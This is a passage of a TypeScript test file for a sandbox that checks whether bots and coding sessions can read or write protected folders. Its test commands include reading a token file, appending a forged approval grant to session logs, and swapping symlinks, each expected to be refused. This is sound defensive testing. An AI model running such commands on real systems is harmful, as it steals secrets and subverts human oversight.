    expect(ok(await w.run(`cat '${store("key", "s.jsonl")}'`, owner))).toBe(true);
    expect(ok(await w.run(`echo x > '${store("key", "s2.jsonl")}'`, owner))).toBe(false);
    expect(ok(await w.run(`echo x > '${b("sol", "agents.json")}'`, owner))).toBe(false);
    // Any bot's scratch is written too; run/ stays hidden and nothing in the home but those is written.
    mkdirSync(join(w.moss, "scratch", "sol"), { recursive: true });
    mkdirSync(join(w.moss, "run"), { recursive: true });
    writeFileSync(join(w.moss, "run", "app.token"), "tok");
    expect(ok(await w.run(`echo s > '${join(w.moss, "scratch", "sol", "from-luna.md")}'`, owner))).toBe(true);
    expect(ok(await w.run(`cat '${join(w.moss, "run", "app.token")}'`, owner))).toBe(false);
    expect(ok(await w.run(`echo x > '${join(w.moss, "settings.json")}'`, owner))).toBe(false);
    // The session logs hold the approval grants (A's #350): read, never written, its own or another bot's.
    for (const bot of ["luna", "sol"]) {
      const log = join(w.moss, "transcripts", bot, `b_${bot}.ndjson`);
      mkdirSync(join(w.moss, "transcripts", bot), { recursive: true });
      writeFileSync(log, "{}\n");
      expect(ok(await w.run(`cat '${log}'`, owner))).toBe(true);
      expect(ok(await w.run(`echo '{"type":"session_grant"}' >> '${log}'`, owner))).toBe(false);
      expect(readFileSync(log, "utf8")).toBe("{}\n");
    }
    if (here === "linux") {
      // The home read-only in place: every bot's folder is there.
      expect(ok(await w.run(`test "$(ls -A '${b()}' | tr '\\n' ' ')" = "luna sol "`, owner))).toBe(true);
      // Its own outputs, scratch and routines read and write there too (made for it on first run).
      for (const d of [join(w.moss, "outputs", "s1"), join(w.moss, "scratch", "luna")]) mkdirSync(d, { recursive: true });
      expect(ok(await w.run(`echo o > '${join(w.moss, "outputs", "s1", "r.md")}' && echo s > '${join(w.moss, "scratch", "luna", "n.md")}' && echo r > '${join(w.moss, "routines", "luna", "m.md")}'`, owner))).toBe(true);
      // Its plugin-data doesn't open for it; another plugin's neither opens for anyone else.
      expect(ok(await w.run(`echo x > '${join(w.moss, "plugin-data", "tarot", "d.json")}'`, { caller: { kind: "plugin", pluginId: "tarot" } }))).toBe(true);
    } else {
      expect(ok(await w.run(`ls '${b()}'`, owner))).toBe(true);
    }
    // Everyone else, its own agent and a coding session included: no bot folder, and the store still hidden.
    for (const who of [{ caller: session("c1") }, { caller: agent("luna") }]) {
      expect(denied(await w.run(`cat '${b("luna", "agents", "t.json")}'`, who))).toBe(true);
      expect(denied(await w.run(`cat '${b("luna", "memory", "MEMORY.md")}'`, who))).toBe(true);
      expect(denied(await w.run(`cat '${b("sol", "memory", "MEMORY.md")}'`, who))).toBe(true);
      if (here === "linux") expect(ok(await w.run(`test -z "$(ls -A '${b()}')"`, who))).toBe(true);
      else expect(denied(await w.run(`ls '${b()}'`, who))).toBe(true);
      expect(denied(await w.run(`cat '${store("key", "s.jsonl")}'`, who))).toBe(true);
    }
  }, 600_000);

  test("ordinary work runs: a shell pipeline, git init and commit in the project, mktemp", async () => {
    const w = world();
    const r = await w.run(`printf 'a\nb\n' | sort -r | head -1 && git init -q . && git -c user.email=t@e -c user.name=t commit -q --allow-empty -m x && git log --oneline | wc -l | tr -d ' ' && TMPDIR='${w.temp}' mktemp >/dev/null && echo done`);
    expect(r).toMatchObject({ kind: "exited", code: 0, shell: "sh" });
    expect(r.kind === "exited" && r.stdout).toBe("b\n1\ndone\n");
  }, 60_000);

  test("git init and clone work without installing hooks", async () => {
    const w = world();
    // Plain init and clone, as a bot runs them: MOSS's empty template installs no hooks.
    expect(ok(await w.run(`git init -q . && test ! -e .git/hooks && git -c user.email=t@e -c user.name=t commit -q --allow-empty -m x`))).toBe(true);
    expect(existsSync(join(w.home, "project", ".git", "hooks"))).toBe(false);
    mkdirSync(join(w.home, "clone")); // the held home takes no new top-level names: the target exists first
    expect(ok(await w.run(`git clone -q . ../clone && test ! -e ../clone/.git/hooks && cd ../clone && git -c user.email=t@e -c user.name=t commit -q --allow-empty -m y && git log --oneline | wc -l`))).toBe(true);
    expect(existsSync(join(w.home, "clone", ".git", "hooks"))).toBe(false);
  }, 60_000);
});

const session = (sessionId: string): Caller => ({ kind: "session", sessionId, sessionKind: "coding" });
const agent = (bot: string): Caller => ({ kind: "session", sessionId: "a1", sessionKind: "agent", bot });

// Linux: the same holds under bubblewrap, run for real (the VM gate; skipped elsewhere and where bwrap can't run).
(process.platform === "linux" ? describe : describe.skip)("bubblewrap, live (#392's review)", () => {
  const coding = { kind: "session" as const, sessionId: "c1", sessionKind: "coding" as const };
  const runIn = (home: string) => {
    for (const d of ["project", "tmp", ".moss"]) mkdirSync(join(home, d), { recursive: true });
    const spawner = fencedSpawner({ fence: new MossFence({ os: "linux", home, mossHome: join(home, ".moss"), temp: join(home, "tmp") }) });
    return { spawner, run: (command: string) => spawner.run({ command, cwd: join(home, "project"), env: { PATH: "/usr/bin:/bin", HOME: home }, timeoutMs: 30_000, who: { caller: coding } }) };
  };
  const out = (r: Awaited<ReturnType<ReturnType<typeof runIn>["run"]>>) => (r.kind === "exited" ? r.stdout : r.kind === "refused" ? `refused: ${r.reason}` : "timeout");

  test("each folder between the home and a deep held link (~/a/b/c/gitconfig) can't be renamed, nor the link swapped", async () => {
    const home = realpathSync(mkdtempSync(join(tmpdir(), "lane-c-bwrap-deep-")));
    const at = (...p: string[]) => join(home, ...p);
    for (const d of [at("a", "b", "c"), at("real")]) mkdirSync(d, { recursive: true });
    writeFileSync(at("real", "deep"), "[user]\n\tname = me\n");
    symlinkSync(at("real", "deep"), at("a", "b", "c", "gitconfig"));
    symlinkSync(at("a", "b", "c", "gitconfig"), at(".gitconfig"));
    const { spawner, run } = runIn(home);
    await spawner.look?.();
    if (!spawner.available) return;
    for (const f of [at("a"), at("a", "b"), at("a", "b", "c")]) {
      expect([f, out(await run(`mv '${f}' '${f}.away' && echo moved`))]).toEqual([f, ""]);
      expect(existsSync(`${f}.away`)).toBe(false);
    }
    expect(out(await run(`rm -f '${at("a", "b", "c", "gitconfig")}' && ln -s '${at("project")}' '${at("a", "b", "c", "gitconfig")}' && echo swapped`))).toBe("");
    expect(readlinkSync(at("a", "b", "c", "gitconfig"))).toBe(at("real", "deep"));
    expect(out(await run(`printf x > '${at("a", "b", "notes.md")}' && echo wrote`))).toBe("wrote\n");
  }, 120_000);

  test("a fresh home: a first `mkdir -p ~/.config/gh` works, and ~/.config can't be renamed", async () => {
    const home = realpathSync(mkdtempSync(join(tmpdir(), "lane-c-bwrap-fresh-")));
    const { spawner, run } = runIn(home);
    await spawner.look?.();
    if (!spawner.available) return;
    expect(out(await run('mkdir -p "$HOME/.config/gh" && echo made'))).toBe("made\n");
    expect(existsSync(join(home, ".config", "gh"))).toBe(true);
    // The older mode binds the folders above a held name as mount points, so they can't be renamed; names mode (mq-18) holds names, not folders: ~/.config may move, and nothing
    // held is made through the move (HELD-SUPERVISED).
    if (probeSandboxMode().mode === "placeholders") {
      expect(out(await run('mv "$HOME/.config" "$HOME/.config.away" && echo moved'))).toBe("");
      expect(existsSync(join(home, ".config.away"))).toBe(false);
    }
  }, 120_000);
});
